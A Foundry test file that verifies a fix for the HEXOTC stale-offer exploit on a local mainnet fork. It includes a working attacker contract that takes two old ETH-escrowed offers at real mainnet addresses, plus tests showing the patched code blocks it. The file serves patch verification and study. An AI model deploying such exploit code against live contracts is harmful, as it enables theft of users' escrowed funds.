// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the HEXOTC stale-offer arbitrage (Aug 2025).
//
// The fix (patch/fix.diff): HEXOTC's can_buy modifier also requires
// `now <= offers[id].timestamp + MAX_OFFER_AGE` (30 days). An offer older than that
// can no longer be taken. Its maker can still cancel it. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/hex-otc.sol) compiled with
// the on-chain contract's exact compiler settings. crypto-training's
// scripts/build-poc-patch.mjs builds it, and the EVM Playground runs the same code in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-Hexotic_exp --match-path test/Hexotic_patch.sol -vv

interface IERC20Min {
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address who) external view returns (uint256);
}

interface IWETHMin {
    function deposit() external payable;
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IUniswapV3PoolMin {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
}

interface IHEXOTC {
    function take(bytes32 id) external payable;
    function make(uint256 pay_amt, uint256 buy_amt) external payable returns (bytes32 id);
    function kill(bytes32 id) external;
    function isActive(uint256 id) external view returns (bool);
    function getOffer(uint256 id) external view returns (uint256, uint256, bytes32);
    function getOwner(uint256 id) external view returns (address);
    function last_offer_id() external view returns (uint256);
}

address constant V3_POOL = 0x9e0905249CeEFfFB9605E034b534544684A58BE6;
IWETHMin constant WETH = IWETHMin(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Min constant HEX = IERC20Min(0x2b591e99afE9f32eAA6214f7B7629768c40Eeb39);
IHEXOTC constant OTC = IHEXOTC(0x204B937FEaEc333E9e6d72D35f1D131f187ECeA1);

/// The DeFiHackLabs attack from test/Hexotic_exp.sol (run inline there), moved into its
/// own contract so it can run against both versions. Same calls, same constants.
contract HexoticAttacker {
    function run() external payable {
        WETH.deposit{value: 0.037 ether}();
        IUniswapV3PoolMin(V3_POOL).swap(address(this), false, 37000000000000000, 1461446703485210103287273052203988822378723970341, "0x00");
        HEX.approve(address(OTC), type(uint256).max);
        OTC.take(0x0000000000000000000000000000000000000000000000000000000000000043);
        OTC.take(0x000000000000000000000000000000000000000000000000000000000000002b);
    }

    receive() external payable {}

    function uniswapV3SwapCallback(int256, int256, bytes calldata) external {
        WETH.transfer(V3_POOL, 37000000000000000);
    }
}

contract HexoticPatchTest is Test {
    uint256 constant SEED = 0.037 ether;
    uint256 constant OFFER_43 = 0x43; // 0.06942 ETH for 69,420 HEX, made 28 Mar 2021
    uint256 constant OFFER_2B = 0x2b; // 0.09 ETH for 22,500 HEX, made 2 Apr 2020
    string constant PATCHED_RUNTIME = "patch/runtime/0x204b937feaec333e9e6d72d35f1d131f187ecea1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 23260641 - 1);
        vm.label(address(OTC), "HEXOTC");
        vm.label(address(HEX), "HEX");
    }

    function _applyPatch() internal {
        vm.etch(address(OTC), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker() internal returns (HexoticAttacker attacker) {
        // CREATE2 with a fixed salt: avoids any collision with code in the fork snapshot.
        attacker = new HexoticAttacker{salt: bytes32(uint256(0x4e3c))}();
        vm.deal(address(this), SEED);
    }

    /// Control: on the original code the attack fills both old offers and keeps the spread.
    function test_vulnerable_exploitFillsStaleOffers() public {
        uint256 escrowBefore = address(OTC).balance;
        HexoticAttacker attacker = _attacker();
        attacker.run{value: SEED}();
        emit log_named_decimal_uint("vulnerable: attacker ETH (seed 0.037)", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: HEXOTC escrow paid out", escrowBefore - address(OTC).balance, 18);
        assertEq(address(attacker).balance, 0.15942 ether, "attacker collects both escrows");
        assertEq(escrowBefore - address(OTC).balance, 0.15942 ether, "escrow drained by 0.15942 ETH");
        assertFalse(OTC.isActive(OFFER_43));
        assertFalse(OTC.isActive(OFFER_2B));
    }

    /// The patched contract: the same attack reverts and both escrows stay with their makers.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 escrowBefore = address(OTC).balance;
        HexoticAttacker attacker = _attacker();
        vm.expectRevert(bytes("cannot buy, offer expired"));
        attacker.run{value: SEED}();
        emit log_named_decimal_uint("patched: HEXOTC escrow before", escrowBefore, 18);
        emit log_named_decimal_uint("patched: HEXOTC escrow after", address(OTC).balance, 18);
        assertEq(address(OTC).balance, escrowBefore, "no escrowed ETH leaves HEXOTC");
        assertEq(address(attacker).balance, 0, "attacker gets nothing");
        assertTrue(OTC.isActive(OFFER_43), "offer 0x43 still on the book");
        assertTrue(OTC.isActive(OFFER_2B), "offer 0x2b still on the book");
    }

    /// The makers of expired offers still get their escrow back through cancel (kill).
    function test_patched_expiredOfferCanBeCancelled() public {
        _applyPatch();
        address maker = OTC.getOwner(OFFER_43);
        (uint256 payAmt,,) = OTC.getOffer(OFFER_43);
        uint256 makerBefore = maker.balance;
        vm.prank(maker);
        OTC.kill(bytes32(OFFER_43));
        emit log_named_decimal_uint("patched: maker refunded", maker.balance - makerBefore, 18);
        assertEq(maker.balance - makerBefore, payAmt, "maker gets the 0.06942 ETH escrow back");
        assertEq(payAmt, 0.06942 ether);
        assertFalse(OTC.isActive(OFFER_43));
    }

    /// A fresh ETH-escrowed offer still fills normally; the same offer expires after 30 days.
    function test_patched_freshOfferFillsAndExpires() public {
        _applyPatch();
        address alice = makeAddr("alice"); // maker: escrows 1 ETH, wants 1,000,000 HEX
        address bob = makeAddr("bob"); // taker
        address carol = makeAddr("carol"); // taker who comes too late
        vm.deal(alice, 2 ether);
        deal(address(HEX), bob, 1_000_000e8);
        deal(address(HEX), carol, 1_000_000e8);

        vm.prank(alice);
        OTC.make{value: 1 ether}(1 ether, 1_000_000e8);
        uint256 id = OTC.last_offer_id();
        assertTrue(OTC.isActive(id));

        vm.warp(block.timestamp + 29 days);
        vm.startPrank(bob);
        HEX.approve(address(OTC), type(uint256).max);
        OTC.take(bytes32(id));
        vm.stopPrank();
        assertEq(bob.balance, 1 ether, "bob receives the escrowed ETH");
        assertEq(HEX.balanceOf(alice), 1_000_000e8, "alice receives her HEX");
        assertFalse(OTC.isActive(id));

        // A second offer left on the book for longer than 30 days can no longer be taken.
        vm.prank(alice);
        OTC.make{value: 1 ether}(1 ether, 1_000_000e8);
        uint256 id2 = OTC.last_offer_id();
        vm.warp(block.timestamp + 30 days + 1);
        vm.startPrank(carol);
        HEX.approve(address(OTC), type(uint256).max);
        vm.expectRevert(bytes("cannot buy, offer expired"));
        OTC.take(bytes32(id2));
        vm.stopPrank();
        assertTrue(OTC.isActive(id2));
    }
}
